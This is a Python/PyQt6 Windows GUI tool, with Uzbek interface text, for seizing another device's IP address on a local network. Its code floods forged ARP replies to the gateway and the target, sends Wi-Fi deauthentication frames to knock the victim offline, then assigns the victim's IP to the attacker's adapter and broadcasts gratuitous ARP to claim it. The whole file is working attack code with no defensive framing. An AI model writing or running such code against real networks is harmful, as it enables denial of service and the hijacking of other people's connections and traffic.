import sys
import subprocess
import ctypes
import re
import time
import socket
import threading
import random
from scapy.all import (ARP, Ether, srp, conf, sendp, get_if_hwaddr, 
                       Dot11, Dot11Deauth, RadioTap, send, getmacbyip)
from scapy.arch.windows import get_windows_if_list
conf.verb = 0
from PyQt6.QtWidgets import (QApplication, QWidget, QVBoxLayout, QHBoxLayout,
                             QLineEdit, QPushButton, QLabel, QMessageBox,
                             QComboBox, QGroupBox, QProgressBar, QCheckBox,
                             QSpinBox, QTextEdit)
from PyQt6.QtCore import Qt, QThread, pyqtSignal, QTimer

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def get_network_adapters():
    try:
        result = subprocess.run(
            'netsh interface show interface',
            shell=True, capture_output=True, text=True, encoding='cp866'
        )
        adapters = []
        for line in result.stdout.split('\n'):
            if any(x in line for x in ['Wi-Fi', 'Ethernet', 'Wireless', 'Local']):
                parts = line.split()
                if len(parts) >= 4:
                    name = ' '.join(parts[3:])
                    if name not in adapters:
                        adapters.append(name)
        return adapters if adapters else ['Wi-Fi']
    except:
        return ['Wi-Fi']

def validate_ip(ip):
    pattern = r'^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$'
    match = re.match(pattern, ip)
    if match:
        parts = [int(x) for x in match.groups()]
        return all(0 <= x <= 255 for x in parts)
    return False

def get_current_ip(adapter):
    try:
        result = subprocess.run(
            f'netsh interface ip show address "{adapter}"',
            shell=True, capture_output=True, text=True, encoding='cp866'
        )
        for line in result.stdout.split('\n'):
            if 'IP Address' in line:
                parts = line.split(':')
                if len(parts) >= 2:
                    return parts[1].strip()
        return None
    except:
        return None

def scan_network_for_ip(target_ip, timeout=2):
    try:
        parts = target_ip.split('.')
        network = f"{parts[0]}.{parts[1]}.{parts[2]}.0/24"
        
        arp_request = ARP(pdst=network)
        broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
        arp_request_broadcast = broadcast / arp_request
        
        answered_list = srp(arp_request_broadcast, timeout=timeout, verbose=False)[0]
        
        devices = []
        for sent, received in answered_list:
            devices.append({'ip': received.psrc, 'mac': received.hwsrc})
        
        for device in devices:
            if device['ip'] == target_ip:
                return device
        return None
    except Exception as e:
        return None

def get_gateway_ip():
    try:
        result = subprocess.run('route print', shell=True, capture_output=True, text=True)
        for line in result.stdout.split('\n'):
            if '0.0.0.0' in line and '128.0.0.0' not in line:
                parts = line.split()
                if len(parts) >= 3:
                    gateway = parts[2]
                    if validate_ip(gateway):
                        return gateway
    except:
        pass
    return "192.168.1.1"

class AggressiveARPFlooder(QThread):
    """Juda agressiv ARP flooding - yuzlab paketlar soniya"""
    progress_signal = pyqtSignal(str)
    stopped = pyqtSignal()
    
    def __init__(self, target_ip, gateway, duration=30, packet_rate=0.01):
        super().__init__()
        self.target_ip = target_ip
        self.gateway = gateway
        self.duration = duration
        self.packet_rate = packet_rate 
        self.running = True
        
    def run(self):
        try:

            our_mac = get_if_hwaddr(conf.iface)
            

            gw_mac = None
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=self.gateway), 
                        timeout=3, verbose=False)
            for sent, received in ans:
                gw_mac = received.hwsrc
                break
                
            if not gw_mac:
                self.progress_signal.emit("❌ Gateway topilmadi")
                return
            

            target_mac = None
            dev = scan_network_for_ip(self.target_ip)
            if dev:
                target_mac = dev['mac']
                self.progress_signal.emit(f"🎯 Target topildi: {target_mac}")
            
            start_time = time.time()
            count = 0
            
            gratuitous = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
                op=2,
                pdst=self.target_ip,
                hwdst="ff:ff:ff:ff:ff:ff",
                psrc=self.target_ip,
                hwsrc=our_mac         
            )
            

            to_gateway = Ether(dst=gw_mac) / ARP(
                op=2,
                pdst=self.gateway,
                hwdst=gw_mac,
                psrc=self.target_ip,
                hwsrc=our_mac
            )
            
            self.progress_signal.emit(f"🚀 ARP Flooding boshlandi ({self.duration}s)")
            
            while time.time() - start_time < self.duration and self.running:

                sendp(gratuitous, verbose=False)
                

                sendp(to_gateway, verbose=False)
                
                if target_mac:
                    to_target = Ether(dst=target_mac) / ARP(
                        op=2,
                        pdst=self.target_ip,
                        hwdst=target_mac,
                        psrc=self.gateway, 
                        hwsrc=our_mac
                    )
                    sendp(to_target, verbose=False)
                    count += 3
                else:
                    count += 2
                
                if count % 100 == 0:
                    self.progress_signal.emit(f"📡 {count} ta paket yuborildi...")
                
                time.sleep(self.packet_rate)
            
            self.progress_signal.emit(f"✅ {count} ta paket yuborildi. To'xtatildi.")
            
        except Exception as e:
            self.progress_signal.emit(f"❌ Xatolik: {str(e)}")
        finally:
            self.stopped.emit()

class DeauthAttacker(QThread):
    """WPA3/WPA2 uchun Deauthentication attack"""
    progress_signal = pyqtSignal(str)
    stopped = pyqtSignal()
    
    def __init__(self, target_ip, duration=10):
        super().__init__()
        self.target_ip = target_ip
        self.duration = duration
        self.running = True
        
    def run(self):
        try:

            target_mac = None
            dev = scan_network_for_ip(self.target_ip)
            if dev:
                target_mac = dev['mac']
            else:
                self.progress_signal.emit("❌ Target tarmoqda topilmadi")
                return
            

            gateway = get_gateway_ip()
            gw_mac = getmacbyip(gateway)
            
            if not gw_mac:
                self.progress_signal.emit("❌ Gateway MAC topilmadi")
                return
            
            self.progress_signal.emit(f"🎯 Deauth: {target_mac} ga qarshi")
            

            deauth_ap_to_client = RadioTap() / Dot11(
                addr1=target_mac,
                addr2=gw_mac,
                addr3=gw_mac,
            ) / Dot11Deauth(reason=7) 
            deauth_client_to_ap = RadioTap() / Dot11(
                addr1=gw_mac,
                addr2=target_mac, 
                addr3=gw_mac,
            ) / Dot11Deauth(reason=2) 
            
            start_time = time.time()
            count = 0
            
            while time.time() - start_time < self.duration and self.running:
                sendp(deauth_ap_to_client, verbose=False, iface=conf.iface)
                time.sleep(0.1)
                sendp(deauth_client_to_ap, verbose=False, iface=conf.iface)
                
                count += 2
                if count % 20 == 0:
                    self.progress_signal.emit(f"⚡ {count} ta deauth yuborildi...")
                
                time.sleep(0.1)
            
            self.progress_signal.emit(f"✅ Deauth to'xtatildi. {count} ta paket")
            
        except Exception as e:
            self.progress_signal.emit(f"❌ Deauth xatolik: {str(e)}")
        finally:
            self.stopped.emit()

class IPTakeoverWorker(QThread):
    """Asosiy ishchi thread"""
    progress_signal = pyqtSignal(int, str)
    log_signal = pyqtSignal(str)
    finished_signal = pyqtSignal(bool, str)
    
    def __init__(self, adapter, target_ip, mask, gw, dns, mode="arp", arp_duration=30):
        super().__init__()
        self.adapter = adapter
        self.target_ip = target_ip
        self.mask = mask
        self.gw = gw
        self.dns = dns
        self.mode = mode
        self.arp_duration = arp_duration
        
    def run(self):
        try:
            self.progress_signal.emit(10, "🔍 Tarmoq tekshirilmoqda...")
            
            if self.mode == "arp":
                self.progress_signal.emit(20, "🚀 ARP Flooding boshlandi...")
                self.log_signal.emit(f"ARP Mode: {self.arp_duration}s davomida hujum")
                
                flooder = AggressiveARPFlooder(self.target_ip, self.gw, 
                                              duration=self.arp_duration, 
                                              packet_rate=0.005)
                flooder.start()
                flooder.wait()
                
            elif self.mode == "deauth":
                self.progress_signal.emit(20, "⚡ Deauth Attack boshlandi...")
                self.log_signal.emit("Deauth Mode: Qurilmani tarmoqdaj chiqarish")
                
                deauth = DeauthAttacker(self.target_ip, duration=10)
                deauth.start()
                deauth.wait()
                
                self.progress_signal.emit(40, "⏳ 5 soniya kutish...")
                time.sleep(5)
            
            self.progress_signal.emit(60, "📝 IP sozlamalari...")
            
            subprocess.run('netsh interface ip delete arpcache', 
                        shell=True, capture_output=True)
            time.sleep(1)
            
            result = subprocess.run(
                f'netsh interface ip set address name="{self.adapter}" static {self.target_ip} {self.mask} {self.gw}', 
                shell=True, capture_output=True, text=True, encoding='cp866'
            )
            
            if result.returncode != 0:
                self.finished_signal.emit(False, f"IP o'rnatilmadi: {result.stderr}")
                return
            
            subprocess.run(
                f'netsh interface ip set dns name="{self.adapter}" static {self.dns}', 
                shell=True, capture_output=True
            )
            
            self.progress_signal.emit(80, "📢 Tarmoqga e'lon qilinmoqda...")
            
            try:
                our_mac = get_if_hwaddr(conf.iface)
                gratuitous = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(
                    op=2, pdst=self.target_ip, hwdst="ff:ff:ff:ff:ff:ff",
                    psrc=self.target_ip, hwsrc=our_mac
                )
                
                for _ in range(10):
                    sendp(gratuitous, verbose=False)
                    time.sleep(0.2)
            except:
                pass
            
            self.progress_signal.emit(100, "✅ Tayyor")
            self.finished_signal.emit(True, "IP muvaffaqiyatli zabt etildi!")
            
        except Exception as e:
            self.finished_signal.emit(False, str(e))

class ForceIPApp(QWidget):
    def __init__(self):
        super().__init__()
        self.worker = None
        self.initUI()

    def initUI(self):
        self.setWindowTitle('IP Zabt Etish - WPA2/WPA3 Professional')
        self.setFixedSize(500, 600)
        
        layout = QVBoxLayout()

        status_text = "✅ Admin" if is_admin() else "❌ Admin huquqi kerak!"
        status_color = "green" if is_admin() else "red"
        self.status_label = QLabel(f"Holat: {status_text}")
        self.status_label.setStyleSheet(f"color: {status_color}; font-weight: bold;")
        layout.addWidget(self.status_label)

        adapter_group = QGroupBox("Tarmoq Adapteri")
        adapter_layout = QVBoxLayout()
        self.adapter_combo = QComboBox()
        self.adapter_combo.addItems(get_network_adapters())
        self.adapter_combo.setEditable(True)
        btn_refresh = QPushButton("🔄 Yangilash")
        btn_refresh.clicked.connect(self.refresh_adapters)
        adapter_layout.addWidget(self.adapter_combo)
        adapter_layout.addWidget(btn_refresh)
        adapter_group.setLayout(adapter_layout)
        layout.addWidget(adapter_group)

        ip_group = QGroupBox("IP Sozlamalari")
        ip_layout = QVBoxLayout()

        ip_row = QHBoxLayout()
        ip_row.addWidget(QLabel("Target IP:"))
        self.ip_input = QLineEdit()
        self.ip_input.setPlaceholderText("192.168.1.100")
        ip_row.addWidget(self.ip_input)
        btn_check = QPushButton("🔍 Tekshirish")
        btn_check.clicked.connect(self.check_ip)
        ip_row.addWidget(btn_check)
        ip_layout.addLayout(ip_row)
        
        self.lbl_status = QLabel("")
        self.lbl_status.setStyleSheet("color: orange; font-weight: bold;")
        ip_layout.addWidget(self.lbl_status)

        for label, default in [("Subnet:", "255.255.255.0"), 
                              ("Gateway:", get_gateway_ip()), 
                              ("DNS:", "8.8.8.8")]:
            row = QHBoxLayout()
            row.addWidget(QLabel(label))
            le = QLineEdit(default)
            setattr(self, f"txt_{label.lower().replace(':', '')}", le)
            row.addWidget(le)
            ip_layout.addLayout(row)
        
        ip_group.setLayout(ip_layout)
        layout.addWidget(ip_group)

        mode_group = QGroupBox("Hujum Rejimi")
        mode_layout = QVBoxLayout()
        
        self.radio_arp = QCheckBox("📡 ARP Flooding (WPA/WPA2) - Juda tez")
        self.radio_arp.setChecked(True)
        self.radio_arp.stateChanged.connect(self.toggle_mode)
        
        self.spin_arp_duration = QSpinBox()
        self.spin_arp_duration.setRange(5, 120)
        self.spin_arp_duration.setValue(30)
        self.spin_arp_duration.setSuffix(" soniya")
        
        arp_layout = QHBoxLayout()
        arp_layout.addWidget(self.radio_arp)
        arp_layout.addWidget(self.spin_arp_duration)
        mode_layout.addLayout(arp_layout)
        
        self.radio_deauth = QCheckBox("⚡ Deauth Attack (WPA2/WPA3) - Qurilmani chiqarib yuborish")
        self.radio_deauth.stateChanged.connect(self.toggle_mode)
        mode_layout.addWidget(self.radio_deauth)
        
        mode_group.setLayout(mode_layout)
        layout.addWidget(mode_group)

        self.log_box = QTextEdit()
        self.log_box.setMaximumHeight(100)
        self.log_box.setPlaceholderText("Loglar...")
        layout.addWidget(self.log_box)

        self.btn_takeover = QPushButton("⚔️ IP ni Zabt Etish")
        self.btn_takeover.setStyleSheet("""
            background-color: #e74c3c; 
            color: white; 
            height: 50px; 
            font-size: 14px; 
            font-weight: bold;
        """)
        self.btn_takeover.clicked.connect(self.start_takeover)
        layout.addWidget(self.btn_takeover)
        
        self.progress = QProgressBar()
        self.progress.setVisible(False)
        layout.addWidget(self.progress)

        btn_dhcp = QPushButton("↺ DHCP ga qaytish")
        btn_dhcp.setStyleSheet("background-color: #3498db; color: white;")
        btn_dhcp.clicked.connect(self.reset_dhcp)
        layout.addWidget(btn_dhcp)

        self.setLayout(layout)

    def toggle_mode(self):
        sender = self.sender()
        if sender == self.radio_arp and self.radio_arp.isChecked():
            self.radio_deauth.setChecked(False)
        elif sender == self.radio_deauth and self.radio_deauth.isChecked():
            self.radio_arp.setChecked(False)

    def refresh_adapters(self):
        self.adapter_combo.clear()
        self.adapter_combo.addItems(get_network_adapters())

    def check_ip(self):
        ip = self.ip_input.text().strip()
        if not validate_ip(ip):
            self.lbl_status.setText("❌ Noto'g'ri IP")
            return
        
        self.lbl_status.setText("🔍 Tekshirilmoqda...")
        dev = scan_network_for_ip(ip)
        if dev:
            self.lbl_status.setText(f"⚠️ Band: {dev['mac']}")
        else:
            self.lbl_status.setText("✅ Bo'sh")

    def log(self, msg):
        self.log_box.append(f"{time.strftime('%H:%M:%S')} - {msg}")

    def start_takeover(self):
        if not is_admin():
            QMessageBox.critical(self, "Xato", "Administrator huquqi kerak!")
            return

        adapter = self.adapter_combo.currentText()
        ip = self.ip_input.text().strip()
        mask = self.txt_subnet.text()
        gw = self.txt_gateway.text()
        dns = self.txt_dns.text()

        if not validate_ip(ip):
            QMessageBox.warning(self, "Xato", "IP noto'g'ri!")
            return

        mode = "deauth" if self.radio_deauth.isChecked() else "arp"
        duration = self.spin_arp_duration.value()

        reply = QMessageBox.warning(
            self, "Tasdiqlash",
            f"{'Deauth Attack' if mode == 'deauth' else 'ARP Flooding'} boshlanmoqda!\n\n"
            f"Target: {ip}\n"
            f"Bu operatsiya tarmoqni vaqtinchalik uzib qo'yishi mumkin.\n"
            f"Davom ettirmoqchimisiz?",
            QMessageBox.StandardButton.Yes | QMessageBox.StandardButton.No
        )
        
        if reply != QMessageBox.StandardButton.Yes:
            return

        self.btn_takeover.setEnabled(False)
        self.progress.setVisible(True)
        self.progress.setValue(0)
        
        self.worker = IPTakeoverWorker(adapter, ip, mask, gw, dns, 
                                      mode=mode, arp_duration=duration)
        self.worker.progress_signal.connect(self.update_progress)
        self.worker.log_signal.connect(self.log)
        self.worker.finished_signal.connect(self.on_finished)
        self.worker.start()

    def update_progress(self, value, text):
        self.progress.setValue(value)
        self.lbl_status.setText(text)
        if value == 100:
            self.progress.setVisible(False)

    def on_finished(self, success, msg):
        self.btn_takeover.setEnabled(True)
        if success:
            self.lbl_status.setText(f"✅ {msg}")
            self.log(f"Muvaffaqiyat: {msg}")
            QMessageBox.information(self, "Tayyor", 
                f"✅ {msg}\n\nIP: {self.ip_input.text()}\nInternetni tekshiring!")
        else:
            self.lbl_status.setText(f"❌ {msg}")
            self.log(f"Xatolik: {msg}")
            QMessageBox.critical(self, "Xatolik", msg)

    def reset_dhcp(self):
        adapter = self.adapter_combo.currentText()
        subprocess.run(f'netsh interface ip set address name="{adapter}" dhcp',
                      shell=True, capture_output=True)
        subprocess.run(f'netsh interface ip set dns name="{adapter}" dhcp',
                      shell=True, capture_output=True)
        self.lbl_status.setText("DHCP ga qaytarildi")

if __name__ == '__main__':
    if is_admin():
        app = QApplication(sys.argv)
        app.setStyle("Fusion")
        window = ForceIPApp()
        window.show()
        sys.exit(app.exec())
    else:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, 
                                           " ".join(sys.argv), None, 1)
